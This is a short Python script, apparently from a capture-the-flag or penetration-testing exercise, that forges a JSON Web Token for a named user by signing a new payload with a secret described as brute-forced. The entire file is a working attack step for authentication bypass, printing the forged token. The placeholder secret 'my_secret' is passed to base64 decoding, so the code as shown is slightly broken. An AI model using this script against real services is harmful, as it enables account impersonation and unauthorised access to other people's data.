import jwt
import base64

# Found secret
secret_key = "my_secret"  # Replace with brute-forced secret

# New payload
new_payload = {'sub': 'seablundy@example.com', 'iat': 1756367899,   "exp": 1756476467}

secret = secret_key.strip()
key_bytes = base64.b64decode(secret)
# Create forged token
token = jwt.encode(new_payload, key_bytes, algorithm="HS256")
print(f"[+] Forged Token: {token}")
